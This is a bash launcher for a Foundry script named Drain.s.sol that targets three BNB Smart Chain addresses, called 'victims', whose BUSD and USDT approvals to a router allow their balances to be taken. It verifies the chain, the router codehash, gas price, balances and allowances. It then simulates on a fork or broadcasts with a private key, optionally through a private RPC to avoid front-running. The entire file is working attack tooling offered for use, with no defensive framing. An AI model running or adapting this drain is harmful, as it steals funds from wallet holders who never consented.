#!/usr/bin/env bash
set -euo pipefail
cd "$(dirname "$0")"

ROUTER="0x375E05F6e12028e933ce598Ad1BEd7f1194aB071"
EXPECTED_CODEHASH="0xd9d407ddf87ae49e0d15c57a670819c37c08ecfa9f6e50607fcf0cfed088d9a6"
BUSD="0xe9e7CEA3DedcA5984780Bafc599bD69ADd087D56"
USDT="0x55d398326f99059fF775485246999027B3197955"
V1="0xCaA6FC52ef7B8Ad621823c4188c676974AfeC5CB"
V2="0xC670D73B27537F2aa8Ad823D413A7BA7E8015C38"
V3="0x061F7BFeA41bF6c4Db938f090Be9354901C704FD"

: "${RPC_URL:?Set RPC_URL to a BSC RPC endpoint (chain id 56)}"

CHAIN_ID="$(cast chain-id --rpc-url "$RPC_URL")"
if [ "$CHAIN_ID" != "56" ]; then
  echo "ABORT: chain id is $CHAIN_ID, expected 56 (BSC)" >&2
  exit 1
fi

CODEHASH="$(cast codehash --rpc-url "$RPC_URL" "$ROUTER")"
if [ "$CODEHASH" != "$EXPECTED_CODEHASH" ]; then
  echo "ABORT: router codehash $CODEHASH != $EXPECTED_CODEHASH" >&2
  exit 1
fi

GAS_PRICE="$(cast gas-price --rpc-url "$RPC_URL")"
MAX_GAS_PRICE_WEI=250000000
if [ "$GAS_PRICE" -gt "$MAX_GAS_PRICE_WEI" ]; then
  echo "ABORT: gas price $GAS_PRICE wei > $MAX_GAS_PRICE_WEI wei; dust extraction is net-negative/negligible" >&2
  exit 1
fi

B1="$(cast call --rpc-url "$RPC_URL" "$BUSD" 'balanceOf(address)(uint256)' "$V1" | awk '{print $1}')"
A1="$(cast call --rpc-url "$RPC_URL" "$BUSD" 'allowance(address,address)(uint256)' "$V1" "$ROUTER" | awk '{print $1}')"
U1="$(cast call --rpc-url "$RPC_URL" "$USDT" 'balanceOf(address)(uint256)' "$V2" | awk '{print $1}')"
UA="$(cast call --rpc-url "$RPC_URL" "$USDT" 'allowance(address,address)(uint256)' "$V2" "$ROUTER" | awk '{print $1}')"
B2="$(cast call --rpc-url "$RPC_URL" "$BUSD" 'balanceOf(address)(uint256)' "$V3" | awk '{print $1}')"
A2="$(cast call --rpc-url "$RPC_URL" "$BUSD" 'allowance(address,address)(uint256)' "$V3" "$ROUTER" | awk '{print $1}')"

if [ "$B1" = "0" ] || [ "$U1" = "0" ] || [ "$B2" = "0" ]; then
  echo "ABORT: at least one target balance is zero (already drained or moved)" >&2
  exit 1
fi
python3 - "$A1" "$B1" "$UA" "$U1" "$A2" "$B2" <<'PYCHK'
import sys
a1,b1,ua,u1,a2,b2 = map(int, sys.argv[1:7])
if a1 < b1 or ua < u1 or a2 < b2:
    print("ABORT: allowance below target balance for at least one victim", file=sys.stderr)
    sys.exit(1)
PYCHK

echo "PREFLIGHT OK chain=56 block=$(cast block-number --rpc-url "$RPC_URL") gasPrice=$GAS_PRICE"
echo "gross_raw BUSD=$((B1+B2)) USDT=$U1"

if [ "${1:-}" = "--broadcast" ]; then
  if [ "${CONFIRM_BROADCAST:-NO}" != "YES" ]; then
    echo "ABORT: pass CONFIRM_BROADCAST=YES with --broadcast" >&2
    exit 1
  fi
  if [ "${ACKNOWLEDGE_DUST_NO_GO:-NO}" != "YES" ]; then
    echo "ABORT: verdict is NO-GO (net ~\$0.085 < \$5; bridge roundtrip ~\$0.49). Set ACKNOWLEDGE_DUST_NO_GO=YES to broadcast dust anyway." >&2
    exit 1
  fi
  : "${PRIVATE_KEY:?Set PRIVATE_KEY for broadcast}"
  TARGET_RPC="${PRIVATE_RPC_URL:-$RPC_URL}"
  if [ -z "${PRIVATE_RPC_URL:-}" ]; then
    echo "WARN: PRIVATE_RPC_URL not set; using public RPC. Dust value makes front-run impact negligible, but set bloXroute BSC protected RPC for private submission."
  fi
  DRY_RUN=false forge script script/Drain.s.sol:DrainScript \
    --rpc-url "$TARGET_RPC" --broadcast --legacy --gas-price "$GAS_PRICE" -vvvv
else
  echo "DRY-RUN mode (no --broadcast). Simulating on fork; no tx will be sent."
  DRY_RUN=true forge script script/Drain.s.sol:DrainScript \
    --fork-url "$RPC_URL" --legacy -vvvv
fi
